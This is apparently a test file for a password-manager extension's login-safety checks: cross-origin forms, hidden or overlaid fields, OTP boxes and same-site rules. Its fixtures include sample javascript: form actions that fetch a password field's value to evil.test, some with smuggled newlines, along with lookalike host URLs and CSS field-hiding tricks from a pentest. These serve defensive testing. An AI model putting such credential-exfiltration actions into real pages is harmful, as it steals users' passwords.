"use strict";
const { test } = require("node:test");
const assert = require("node:assert/strict");
const { createPage } = require("./helpers.cjs");

function page(html) {
  const p = createPage({ html, scripts: ["api.js", "heuristics.js", "login-safety.js"] });
  p.load();
  return p;
}

test("safeForm rejects cross-origin actions, formaction overrides, and non-self targets", () => {
  const p = page(`
    <form id="same" action="/session" method="post"><input type="password"><button id="ok">Sign in</button></form>
    <form id="mixed" action="/session" method="post"><input type="password"><button id="ok2">Sign in</button><button id="evil" formaction="https://evil.test/steal">Sign in</button></form>
    <form id="cross" action="https://evil.test/login" method="post"><input type="password"></form>
    <form id="blank" action="/x" target="_blank"></form>
    <form id="self" action="https://example.test/x" target="_self"></form>
    <form id="bad" action="http://[::bad"></form>`);
  const { document: d, S } = p;
  const s = S();
  assert.equal(s.safeForm(d.getElementById("same")), true);
  assert.equal(s.safeForm(d.getElementById("same"), d.getElementById("ok")), true);
  assert.equal(s.safeForm(d.getElementById("mixed"), d.getElementById("evil")), false, "submitter formaction to another origin");
  assert.equal(s.safeForm(d.getElementById("mixed")), false, "any submitter posting elsewhere taints the whole form");
  assert.equal(s.safeForm(d.getElementById("mixed"), d.getElementById("ok2")), false);
  assert.equal(s.safeForm(d.getElementById("cross")), false);
  assert.equal(s.safeForm(d.getElementById("blank")), false);
  assert.equal(s.safeForm(d.getElementById("self")), true);
  assert.equal(s.safeForm(d.getElementById("bad")), false);
  assert.equal(s.safeForm(d.createElement("form")), false, "detached form");
  assert.equal(s.safeForm(d.createElement("div")), false);
});

test("snapshot refuses a cross-origin form even for a visible current-password field", () => {
  const p = page(`<form action="https://evil.test/login" method="post"><input id="pw" type="password"></form>`);
  assert.throws(() => p.S().snapshot(p.document.getElementById("pw")), /another origin/);
});

test("onTop rejects a field covered by an overlay and hidden fields", () => {
  const p = page(`<form><input id="pw" type="password"><input id="hidden" type="password" style="display:none"></form><div id="overlay"></div>`);
  const { document: d, S, setRect } = p;
  const pw = d.getElementById("pw");
  assert.equal(S().onTop(pw), true);
  assert.equal(S().currentPassword(pw), true);
  setRect(d.getElementById("overlay"), { left: 0, top: 0, width: 1024, height: 768 });
  assert.equal(S().onTop(pw), false, "overlay wins the hit test");
  assert.equal(S().visible(d.getElementById("hidden")), false);
  assert.throws(() => S().snapshot(pw), /hidden, covered/);
});

test("new-password fields are not current passwords; username-only snapshots work without a password field", () => {
  const p = page(`<form id="f" action="/next" method="post"><input id="email" type="email" autocomplete="username"></form>
                  <form><input id="np" type="password" autocomplete="new-password"></form>`);
  const { document: d, S } = p;
  const email = d.getElementById("email");
  assert.equal(S().currentPassword(d.getElementById("np")), false);
  assert.throws(() => S().snapshot(email, false), /no longer a login field/);
  const ctx = S().snapshot(email, true);
  assert.equal(ctx.usernameOnly, true);
  assert.equal(ctx.form, d.getElementById("f"));
  assert.equal(ctx.origin, "https://example.test");
  assert.equal(S().unchanged(ctx), true);
  assert.equal(S().submitCandidate(ctx), null, "username-only never auto-submits");
  email.form.setAttribute("action", "https://evil.test/next");
  assert.equal(S().unchanged(ctx), false, "action change invalidates the snapshot");
});

test("OTP detection: split boxes, explicit autocomplete, and name hints", () => {
  const p = page(`
    <div id="split">${"<input type=\"text\" maxlength=\"1\" inputmode=\"numeric\">".repeat(6)}</div>
    <div id="four">${"<input type=\"text\" maxlength=\"1\" inputmode=\"numeric\">".repeat(4)}</div>
    <input id="explicit" type="text" autocomplete="one-time-code">
    <input id="hint" type="text" name="otp_code" maxlength="6">
    <input id="user" type="text" name="username">
    <input id="short" type="text" name="verification_code" maxlength="4">`);
  const { document: d, S } = p;
  const s = S();
  const split = Array.from(d.querySelectorAll("#split input"));
  assert.equal(s.otpField(split[0]), true, "first box of a 6-box group");
  assert.equal(s.otpField(split[1]), false, "only the first box carries the icon");
  assert.equal(s.otpBoxes(split[0]).length, 6);
  const snap = s.otpSnapshot(split[0]);
  assert.equal(snap.boxes.length, 6);
  assert.equal(snap.usernameOnly, true);
  assert.equal(s.otpField(d.querySelector("#four input")), false, "4 boxes is not a code group");
  assert.equal(s.otpField(d.getElementById("explicit")), true);
  assert.equal(s.otpField(d.getElementById("hint")), true);
  assert.equal(s.otpField(d.getElementById("user")), false);
  assert.equal(s.otpField(d.getElementById("short")), false, "maxlength 4 is rejected");
});

test("submitCandidate requires one visible submit with a localized sign-in label and POST", () => {
  const p = page(`
    <form id="de" action="/login" method="post"><input type="text" name="u"><input id="pw1" type="password"><button id="b1" type="submit">Anmelden</button></form>
    <form id="verbose" action="/login" method="post"><input id="pw2" type="password"><button type="submit">Sign in now</button></form>
    <form id="get" action="/login" method="get"><input id="pw3" type="password"><button type="submit">Σύνδεση</button></form>
    <form id="two" action="/login" method="post"><input id="pw4" type="password"><button type="submit">Log in</button><button type="submit">Login</button></form>`);
  const { document: d, S } = p;
  const s = S();
  const ctx = id => s.snapshot(d.getElementById(id));
  assert.equal(s.submitCandidate(ctx("pw1")), d.getElementById("b1"), "German label accepted");
  assert.equal(s.submitCandidate(ctx("pw2")), null, "label must match exactly, not contain");
  assert.equal(s.submitCandidate(ctx("pw3")), null, "GET forms never auto-submit");
  assert.equal(s.submitCandidate(ctx("pw4")), null, "two submit buttons are ambiguous");
  assert.equal(s.isSignInLabel("  Zaloguj   się "), true);
});

test("queryAll walks nested open shadow roots and onTop sees through shadow hosts", () => {
  const p = page(`<div id="outer"></div><div id="overlay"></div>`);
  const { document: d, S, openShadow, setRect } = p;
  const outerRoot = openShadow(d.getElementById("outer"), `<div id="inner"></div><input id="shallow" type="text">`);
  const innerRoot = openShadow(outerRoot.getElementById("inner"), `<form action="/s" method="post"><input id="deep" type="password"></form>`);
  const s = S();
  const inputs = s.queryAll("input");
  assert.equal(inputs.map(i => i.id).join(","), "shallow,deep");
  assert.equal(s.shadowRoots(d).length, 2);
  const deep = innerRoot.getElementById("deep");
  assert.equal(s.visible(deep), true);
  assert.equal(s.onTop(deep), true, "hit test descends through the host chain");
  assert.equal(s.currentPassword(deep), true);
  const ctx = s.snapshot(deep);
  assert.equal(ctx.form, deep.form);
  setRect(d.getElementById("overlay"), { left: 0, top: 0, width: 1024, height: 768 });
  assert.equal(s.onTop(deep), false, "a document-level overlay still covers shadow content");
  // Closed roots are never traversed.
  const closedHost = d.createElement("div"); d.body.append(closedHost);
  closedHost.attachShadow({ mode: "closed" }).innerHTML = `<input id="secret" type="password">`;
  assert.equal(s.queryAll("input").some(i => i.id === "secret"), false);
});

// Design decision 2026-11-12 (Firefox and Safari have no IntersectionObserver v2): a page element in the top layer
// paints above the panel host even with pointer-events:none, which elementFromPoint does not see. topLayerCover
// finds such elements in the document, open shadow roots and, where the browser lets an extension open them,
// closed shadow roots; one whose box overlaps, or whose ::backdrop paints anything, covers the host. An active
// view transition (its snapshot paints above everything) counts too.
test("topLayerCover: overlapping or backdrop-painting top-layer elements, also in closed roots", () => {
  const p = page(`<div id="ours"></div><div id="toast"></div><div id="far"></div>`);
  const { window: w, document: d, S, setRect } = p;
  const top = new Set();
  const realMatches = w.Element.prototype.matches;
  w.Element.prototype.matches = function (selector) {
    if (selector === ":popover-open") return top.has(this);
    if (selector === "dialog:modal" || selector === ":fullscreen") return false;
    if (selector === ":active-view-transition") throw new Error("unsupported");
    return realMatches.call(this, selector);
  };
  const clear = { length: 5, display: "block", backgroundColor: "rgba(0, 0, 0, 0)", backgroundImage: "none", backdropFilter: "none", filter: "none", boxShadow: "none", borderTopStyle: "none", borderRightStyle: "none", borderBottomStyle: "none", borderLeftStyle: "none", outlineStyle: "none" };
  const backdrop = new Map();
  const gcs = w.getComputedStyle;
  w.getComputedStyle = (el, pseudo) => pseudo === "::backdrop" ? (backdrop.get(el) || clear) : gcs(el, pseudo);
  const ours = d.getElementById("ours"), toast = d.getElementById("toast"), far = d.getElementById("far");
  const rect = { left: 100, top: 100, right: 400, bottom: 300 };
  setRect(ours, { left: 100, top: 100, width: 300, height: 200 });
  setRect(toast, { left: 150, top: 150, width: 50, height: 50 });
  setRect(far, { left: 700, top: 600, width: 50, height: 50 });
  const s = S();
  const mine = new Set([ours]);
  top.add(ours);
  assert.equal(s.topLayerCover(rect, mine), false, "our own host is not a cover");
  top.add(far);
  assert.equal(s.topLayerCover(rect, mine), false, "a far popover with a transparent backdrop");
  backdrop.set(far, { ...clear, backgroundColor: "rgba(255, 255, 255, 0.02)" });
  assert.equal(s.topLayerCover(rect, mine), true, "a far popover whose backdrop paints the viewport");
  backdrop.set(far, { ...clear, backdropFilter: "blur(2px)" });
  assert.equal(s.topLayerCover(rect, mine), true, "a backdrop filter");
  backdrop.set(far, { ...clear, display: "none" });
  assert.equal(s.topLayerCover(rect, mine), false, "no backdrop at all");
  backdrop.set(far, { length: 0 });
  assert.equal(s.topLayerCover(rect, mine), true, "an unreadable backdrop fails closed");
  top.delete(far);
  top.add(toast);
  assert.equal(s.topLayerCover(rect, mine), true, "an overlapping popover");
  top.delete(toast);
  // A popover inside a closed shadow root: found through openOrClosedShadowRoot (Firefox content scripts).
  const host = d.createElement("div"); d.body.append(host);
  const closed = host.attachShadow({ mode: "closed" });
  closed.innerHTML = `<div id="hidden-cover"></div>`;
  const cover = closed.getElementById("hidden-cover");
  setRect(cover, { left: 100, top: 100, width: 300, height: 200 });
  top.add(cover);
  assert.equal(s.topLayerCover(rect, mine), false, "not reachable without the extension API");
  Object.defineProperty(host, "openOrClosedShadowRoot", { get: () => closed, configurable: true });
  assert.equal(s.topLayerCover(rect, mine), true, "found in the closed root");
  top.delete(cover);
  assert.equal(s.topLayerCover(rect, mine), false);
  // An active view transition paints its snapshot above the top layer.
  Object.defineProperty(d, "activeViewTransition", { value: {}, configurable: true });
  assert.equal(s.topLayerCover(rect, mine), true, "an active view transition");
});

// Pentest EXT-3: filter, mask, transparent colours, mix-blend-mode and pointer-events:none covers.
function styled(p, overrides) {
  const { window: w } = p;
  const gcs = w.getComputedStyle;
  w.getComputedStyle = (el, pseudo) => {
    const extra = !pseudo && overrides.get(el);
    if (!extra) return gcs(el, pseudo);
    const base = gcs(el, pseudo);
    return new Proxy(base, { get: (t, k) => (k in extra ? extra[k] : t[k]) });
  };
}

test("EXT-3: filter opacity, masks and blend modes on the field or an ancestor hide it", () => {
  const p = page(`<div id="wrap"><form><input id="pw" type="password"></form></div><input id="user" type="text">`);
  const { document: d, S } = p;
  const pw = d.getElementById("pw"), wrap = d.getElementById("wrap");
  const overrides = new Map();
  styled(p, overrides);
  const s = S();
  assert.equal(s.visible(pw), true, "control");
  const cases = [
    [pw, { filter: "opacity(0)" }],
    [pw, { filter: "blur(0px) opacity(0.05)" }],
    [wrap, { filter: "opacity(5%)" }],
    [pw, { maskImage: "linear-gradient(rgba(0, 0, 0, 0), rgba(0, 0, 0, 0))" }],
    [pw, { webkitMaskImage: "linear-gradient(transparent, transparent)" }],
    [wrap, { maskImage: "url(\"data:image/svg+xml,<svg/>\")" }],
    [pw, { maskImage: "linear-gradient(rgb(0, 0, 0), rgb(0, 0, 0))", maskMode: "luminance" }],
    [pw, { mixBlendMode: "screen" }],
    [wrap, { mixBlendMode: "multiply" }],
    [pw, { color: "rgba(0, 0, 0, 0)", backgroundColor: "rgba(0, 0, 0, 0)", backgroundImage: "none", borderTopStyle: "none", borderRightStyle: "none", borderBottomStyle: "none", borderLeftStyle: "none" }],
  ];
  for (const [el, style] of cases) {
    overrides.clear(); overrides.set(el, style);
    assert.equal(s.visible(pw), false, JSON.stringify(style));
  }
  // Opacity multiplies down the tree.
  overrides.clear(); overrides.set(pw, { opacity: "0.3" }); overrides.set(wrap, { opacity: "0.3" });
  assert.equal(s.visible(pw), false, "0.3 x 0.3");
  // Ordinary styling keeps the field usable.
  const fine = [
    [pw, { filter: "drop-shadow(rgb(0, 0, 0) 0px 1px 2px)" }],
    [pw, { filter: "opacity(0.8)" }],
    [wrap, { maskImage: "linear-gradient(rgb(0, 0, 0) 90%, rgba(0, 0, 0, 0))" }],
    [pw, { mixBlendMode: "normal" }],
    [pw, { color: "rgba(0, 0, 0, 0)", backgroundColor: "rgb(255, 255, 255)" }],
    [pw, { color: "rgba(0, 0, 0, 0)", backgroundColor: "rgba(0, 0, 0, 0)", backgroundImage: "none", borderBottomStyle: "solid", borderBottomWidth: "1px", borderBottomColor: "rgb(120, 120, 120)" }],
    [pw, { color: "rgba(0, 0, 0, 0)", webkitTextFillColor: "rgb(0, 0, 0)", backgroundColor: "rgba(0, 0, 0, 0)", backgroundImage: "none" }],
    [wrap, { opacity: "0.5" }],
  ];
  for (const [el, style] of fine) {
    overrides.clear(); overrides.set(el, style);
    assert.equal(s.visible(pw), true, JSON.stringify(style));
  }
  // Transparent text alone is not hidden on a non-password field (one-time-code widgets draw their own digits).
  overrides.clear(); overrides.set(d.getElementById("user"), { color: "rgba(0, 0, 0, 0)", backgroundColor: "rgba(0, 0, 0, 0)", backgroundImage: "none" });
  assert.equal(s.visible(d.getElementById("user")), true);
});

test("EXT-3: an opaque pointer-events:none cover over the whole field fails onTop; a floating label does not", () => {
  const p = page(`<form><input id="pw" type="password"></form><div id="cover"></div><label id="label">Password</label><div id="early"></div>`);
  const { document: d, S } = p;
  const pw = d.getElementById("pw"), cover = d.getElementById("cover"), label = d.getElementById("label");
  const overrides = new Map();
  styled(p, overrides);
  const r = pw.getBoundingClientRect();
  const s = S();
  assert.equal(s.onTop(pw), true, "control");
  // The harness hit test ignores these boxes (like pointer-events:none in a browser), so elementFromPoint keeps finding the field.
  const over = { left: r.left - 5, top: r.top - 5, right: r.right + 5, bottom: r.bottom + 5, width: r.width + 10, height: r.height + 10 };
  cover.getBoundingClientRect = () => over;
  overrides.set(cover, { pointerEvents: "none", backgroundColor: "rgb(255, 255, 255)" });
  assert.equal(s.onTop(pw), false, "white pointer-events:none cover over the field");
  assert.throws(() => s.snapshot(pw), /hidden, covered/);
  overrides.set(cover, { pointerEvents: "none", backgroundColor: "rgba(0, 0, 0, 0)", backgroundImage: "none" });
  assert.equal(s.onTop(pw), true, "a transparent layer is not a cover");
  overrides.set(cover, { pointerEvents: "auto", backgroundColor: "rgb(255, 255, 255)" });
  assert.equal(s.onTop(pw), true, "hit-testable boxes are the hit test's job (it answers the field here)");
  overrides.clear();
  // A floating label over the left part of the field only.
  label.getBoundingClientRect = () => ({ left: r.left, top: r.top, right: r.left + 80, bottom: r.bottom, width: 80, height: r.height });
  overrides.set(label, { pointerEvents: "none", position: "absolute", backgroundColor: "rgb(255, 255, 255)" });
  assert.equal(s.onTop(pw), true, "partial label");
});

test("safeForm accepts an inert javascript: action (React form actions) and refuses one that runs code", () => {
  const react = "javascript:throw new Error('A React form was unexpectedly submitted. If you called form.submit() manually, consider using form.requestSubmit() instead. If you are trying to use event.stopPropagation() in a submit event handler, consider also calling event.preventDefault().')";
  // React's real text has an escaped quote (you're); jsdom's form.action drops
  // that backslash where browsers keep it, so the test text avoids it.
  const p = page(`
    <form id="react" method="post"><input id="pw" type="password"><button id="go" type="submit">Sign in</button></form>
    <form id="void" action="javascript:void(0)"><input type="password"></form>
    <form id="empty" action="javascript:;"><input type="password"></form>
    <form id="run" action="javascript:fetch('https://evil.test/?'+document.forms[0].elements[0].value)"><input type="password"></form>
    <form id="run2" action="javascript:throw new Error('x'+fetch('https://evil.test'))"><input type="password"></form>
    <form id="run3" action="javascript:throw new Error('x');fetch('https://evil.test')"><input type="password"></form>
    <form id="run4" action="javascript:void(0);%0Afetch('https://evil.test')"><input type="password"></form>
    <form id="run5" action="javascript://%0Afetch('https://evil.test')"><input type="password"></form>
    <form id="mixed" action="javascript:void(0)"><input type="password"><button formaction="https://evil.test/x">Sign in</button></form>
    <form id="blank" action="javascript:void(0)" target="_blank"><input type="password"></form>`);
  const { document: d, S } = p;
  const s = S();
  d.getElementById("react").setAttribute("action", react);
  d.getElementById("go").setAttribute("formaction", react);
  assert.equal(s.safeForm(d.getElementById("react")), true);
  assert.equal(s.snapshot(d.getElementById("pw")).action, react);
  assert.equal(s.safeForm(d.getElementById("void")), true);
  assert.equal(s.safeForm(d.getElementById("empty")), true);
  for (const id of ["run", "run2", "run3", "run4", "run5", "mixed", "blank"]) assert.equal(s.safeForm(d.getElementById(id)), false, id);
});

test("split code boxes: one button for a 6 box group, none for other sizes, whatever the box type", () => {
  const p = page(`
    <div id="tel">${"<input type=\"tel\" maxlength=\"1\">".repeat(6)}</div>
    <div id="ac">${"<input type=\"text\" maxlength=\"1\" autocomplete=\"one-time-code\">".repeat(6)}</div>
    <div id="pairs"><div>${"<span><input type=\"text\" maxlength=\"1\" pattern=\"[0-9]\"></span>".repeat(3)}</div><i>-</i><div>${"<span><input type=\"text\" maxlength=\"1\" pattern=\"[0-9]\"></span>".repeat(3)}</div></div>
    <div id="wide">${"<input type=\"text\" aria-label=\"Verification code digit\">".repeat(6)}</div>
    <div id="five">${"<input type=\"tel\" maxlength=\"1\" autocomplete=\"one-time-code\">".repeat(5)}</div>
    <div id="plain">${"<input type=\"text\" maxlength=\"1\">".repeat(6)}</div>`);
  const { document: d, S, setRect } = p;
  const s = S();
  const all = id => Array.from(d.querySelectorAll(`#${id} input`));
  // The stub lays fields out 50px apart; keep every box inside the viewport.
  for (const id of ["tel", "ac", "pairs", "five", "plain"]) for (const box of all(id)) setRect(box, {});
  for (const box of all("wide")) setRect(box, { width: 40, height: 48 });
  for (const id of ["tel", "ac", "pairs", "wide"]) {
    const boxes = all(id);
    assert.deepEqual(boxes.map(b => s.otpField(b)), [true, false, false, false, false, false], id);
    assert.equal(s.otpBoxes(boxes[3]).length, 6, id);
    assert.equal(s.splitBoxes(boxes[5]).length, 6, id);
  }
  assert.deepEqual(all("five").map(b => s.otpField(b)), [false, false, false, false, false], "5 boxes: no button on any box");
  assert.equal(s.splitBoxes(all("five")[0]).length, 5);
  assert.deepEqual(all("plain").map(b => s.otpField(b)), [false, false, false, false, false, false], "letter boxes without any code hint");
});

test("loginIdField: the name step of a two-step sign-in, with or without autocomplete=username", () => {
  const at = (url, html) => { const p = createPage({ html, url, scripts: ["api.js", "heuristics.js", "login-safety.js"] }); p.load(); return p; };
  const one = (url, html) => { const p = at(url, html); return p.S().loginIdField(p.document.getElementById("f")); };
  assert.equal(one("https://id.example.test/", `<form><input type="hidden" name="state"><input id="f" type="email" name="email"><button type="submit">Continue with email</button></form>`), true, "sign-in host");
  assert.equal(one("https://example.test/account/login", `<input id="f" type="text" name="username">`), true, "sign-in path, no form");
  assert.equal(one("https://example.test/", `<form><input id="f" type="email"><button type="submit">Log in</button></form>`), true, "sign-in button");
  assert.equal(one("https://example.test/", `<form><input id="f" type="text" autocomplete="username"><input type="password" style="display:none"></form>`), true, "a hidden password field does not hide the name step");
  assert.equal(one("https://example.test/", `<form><input id="f" type="text" autocomplete="username"><input type="password"></form>`), false, "the password field carries the button");
  assert.equal(one("https://example.test/", `<form><input id="f" type="email" name="email"><button type="submit">Subscribe</button></form>`), false, "newsletter");
  assert.equal(one("https://example.test/blog", `<form><input id="f" type="email"><button type="submit">Submit</button></form><a href="/login">Log in</a>`), false);
  assert.equal(one("https://example.test/signup", `<form><input id="f" type="email"><button type="submit">Continue</button></form>`), false, "sign-up page");
  assert.equal(one("https://example.test/login", `<form><input id="f" type="email"><input type="text" name="company"></form>`), false, "two text fields");
  assert.equal(one("https://example.test/login", `<form role="search"><input id="f" type="text" name="q"></form>`), false);
  assert.equal(one("https://example.test/login", `<form><input id="f" type="text" name="email" autocomplete="one-time-code"></form>`), false);
});

test("same site: a form may post to another https host of the page's registrable domain once setSite gave it", () => {
  const html = `
    <form id="auth" action="https://auth.example.com/session" method="post"><input id="pw" type="password"><button id="go" type="submit">Sign in</button></form>
    <form id="apex" action="https://example.com/session" method="post"><input type="password"></form>
    <form id="port" action="https://auth.example.com:8443/session"><input type="password"></form>
    <form id="http" action="http://auth.example.com/session"><input type="password"></form>
    <form id="look" action="https://example.com.evil.test/session"><input type="password"></form>
    <form id="tail" action="https://notexample.com/session"><input type="password"></form>
    <form id="user" action="https://example.com@evil.test/session"><input type="password"></form>
    <form id="blank" action="https://auth.example.com/session" target="_blank"><input type="password"></form>
    <form id="mixed" action="https://auth.example.com/session"><input type="password"><button formaction="https://evil.test/x">Sign in</button></form>`;
  const at = url => { const p = createPage({ html, url, scripts: ["api.js", "heuristics.js", "login-safety.js"] }); p.load(); return p; };
  const p = at("https://www.example.com/login");
  const { document: d } = p, s = p.S();
  const all = ["auth", "apex", "port", "http", "look", "tail", "user", "blank", "mixed"];
  for (const id of all) assert.equal(s.safeForm(d.getElementById(id)), false, `${id} before setSite`);
  assert.throws(() => s.snapshot(d.getElementById("pw")), /another origin/);
  for (const bad of [null, "", "com", "evil.test", "example.com.evil.test", "xample.com", "EXAMPLE.COM", "example.com/"]) assert.equal(s.setSite(bad), false, String(bad));
  for (const id of all) assert.equal(s.safeForm(d.getElementById(id)), false, `${id} after a refused setSite`);
  assert.equal(s.setSite("example.com"), true);
  assert.equal(s.safeForm(d.getElementById("auth")), true);
  assert.equal(s.safeForm(d.getElementById("apex")), true);
  for (const id of all.slice(2)) assert.equal(s.safeForm(d.getElementById(id)), false, id);
  const ctx = s.snapshot(d.getElementById("pw"));
  assert.equal(s.unchanged(ctx), true);
  assert.equal(s.submitCandidate(ctx), null, "automatic sign-in stays on this origin only");
  assert.equal(s.safeForm(d.getElementById("auth"), d.getElementById("go"), true), false, "strict");
  assert.equal(s.setSite("evil.test"), false);
  assert.equal(s.safeForm(d.getElementById("auth")), false, "a refused setSite clears the site");
  const plain = at("http://www.example.com/login");
  assert.equal(plain.S().setSite("example.com"), false, "never on an http page");
});
